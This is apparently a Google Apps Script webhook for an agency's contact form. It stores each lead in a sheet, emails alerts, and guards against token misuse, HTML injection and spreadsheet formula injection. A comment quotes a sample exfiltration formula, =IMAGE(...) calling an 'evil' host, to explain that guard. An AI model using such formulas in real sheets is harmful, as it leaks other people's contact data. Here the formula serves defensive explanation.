/**
 * arcvel contact-form → Google Sheet webhook.
 *
 * Setup:
 *  1. Create a new Google Sheet (in the Google account for business@arcvel.tech).
 *  2. Extensions → Apps Script. Delete the sample code, paste ALL of this file.
 *  3. In Apps Script Project Settings → Script Properties, add SHEET_WEBHOOK_TOKEN
 *     with a generated secret. Set the same value in .env.local and the Worker.
 *  4. Deploy → New deployment → type "Web app".
 *     (Updating an existing deployment? Deploy → Manage deployments → edit →
 *      Version: "New version". Saving the code alone does NOT change the live URL's code.)
 *       - Execute as: Me
 *       - Who has access: Anyone
 *     Click Deploy, authorize when prompted, and copy the Web app URL.
 *  5. Put that URL in .env.local as SHEET_WEBHOOK_URL, then restart `next dev`.
 *
 * Each submission is appended as one row to a "Leads" tab (created on first run,
 * with a header row). Newest submissions land at the bottom. It also emails an
 * alert to NOTIFY_TO from this Google account (Gmail quota: ~100 emails/day).
 * The first deploy after adding email asks you to authorize sending mail.
 */

var NOTIFY_TO = 'business@arcvel.tech' // where lead alerts are emailed (empty = no email)

var HEADERS = ['Timestamp', 'Name', 'Email', 'Phone', 'Role', 'Company', 'Website', 'Project type', 'Services', 'Timeline', 'Budget', 'Referral', 'Problem']

function doPost(e) {
  var secret = PropertiesService.getScriptProperties().getProperty('SHEET_WEBHOOK_TOKEN')
  if (!secret) return json({ ok: false, error: 'unauthorized' })
  if (!e || !e.postData || e.postData.length > 64 * 1024) {
    return json({ ok: false, error: 'invalid request' })
  }

  var data
  try {
    data = JSON.parse(e.postData.contents)
  } catch (err) {
    return json({ ok: false, error: 'invalid request' })
  }
  if (!data || data.token !== secret) return json({ ok: false, error: 'unauthorized' })

  var lock = LockService.getScriptLock()
  try {
    lock.waitLock(30000)
    var ss = SpreadsheetApp.getActiveSpreadsheet()
    var sheet = ss.getSheetByName('Leads') || ss.insertSheet('Leads')
    // Header is (re)written whenever it's missing or out of date, so an existing
    // sheet from an older version of this script picks up the new columns.
    if (sheet.getLastRow() === 0 || sheet.getRange(1, 1, 1, HEADERS.length).getValues()[0].join('|') !== HEADERS.join('|')) {
      sheet.getRange(1, 1, 1, HEADERS.length).setValues([HEADERS]).setFontWeight('bold')
      sheet.setFrozenRows(1)
    }
    sheet.appendRow([
      new Date(),
      cell(data.name),
      cell(data.email),
      cell(data.phone),
      cell(data.role),
      cell(data.company),
      cell(data.website),
      cell(data.type),
      cell(data.services),
      cell(data.timeline),
      cell(data.budget),
      cell(data.referral),
      cell(data.problem),
    ])
    // The row is the record; a failed alert email must not fail the submission.
    var mailed = false
    try {
      mailed = sendAlert(data)
    } catch (err) {
      console.error('Alert email failed', err)
    }
    return json({ ok: true, mailed: mailed })
  } catch (err) {
    console.error('Sheet submission failed')
    return json({ ok: false, error: 'could not save submission' })
  } finally {
    if (lock.hasLock()) lock.releaseLock()
  }
}

var FIELDS = [['Name', 'name'], ['Email', 'email'], ['Phone', 'phone'], ['Role', 'role'], ['Company', 'company'], ['Website', 'website'], ['Project type', 'type'], ['Needs', 'services'], ['Timeline', 'timeline'], ['Budget', 'budget'], ['Heard via', 'referral']]

function sendAlert(data) {
  if (!NOTIFY_TO) return false
  var rows = FIELDS.map(function (f) {
    return '<tr><td style="padding:6px 16px 6px 0;color:#8d9aaa;font:14px/1.5 sans-serif;vertical-align:top">' + esc(f[0]) + '</td><td style="padding:6px 0;color:#0b0f14;font:14px/1.5 sans-serif">' + esc(data[f[1]] || '—') + '</td></tr>'
  }).join('')
  var html = '<div style="max-width:560px"><h2 style="font:600 18px sans-serif;color:#0b0f14">New project brief</h2><table style="border-collapse:collapse;margin:12px 0">' + rows + '</table><p style="color:#8d9aaa;font:14px sans-serif;margin:16px 0 4px">What they\'re trying to solve</p><p style="color:#0b0f14;font:14px/1.7 sans-serif;white-space:pre-wrap">' + esc(data.problem || '') + '</p></div>'
  var text = FIELDS.map(function (f) { return f[0] + ': ' + (data[f[1]] || '—') }).join('\n') + '\n\nProblem:\n' + (data.problem || '')
  // The recipient is fixed; the visitor's address only goes in replyTo, so the
  // form can never be used to send mail to anyone else.
  MailApp.sendEmail({
    to: NOTIFY_TO,
    replyTo: data.email || undefined,
    name: 'arcvel Leads',
    subject: 'New project brief — ' + (data.name || 'Unknown'),
    htmlBody: html,
    body: text,
  })
  return true
}

// Sheets runs any value starting with = + - @ as a formula, so a visitor could
// submit e.g. =IMAGE("https://evil/?"&C:C) to leak other leads when the sheet is
// opened. A leading apostrophe forces it to be stored as plain text.
function cell(v) {
  var s = String(v || '')
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s
}

function esc(s) {
  return String(s).replace(/[&<>"']/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  })
}

function json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON)
}
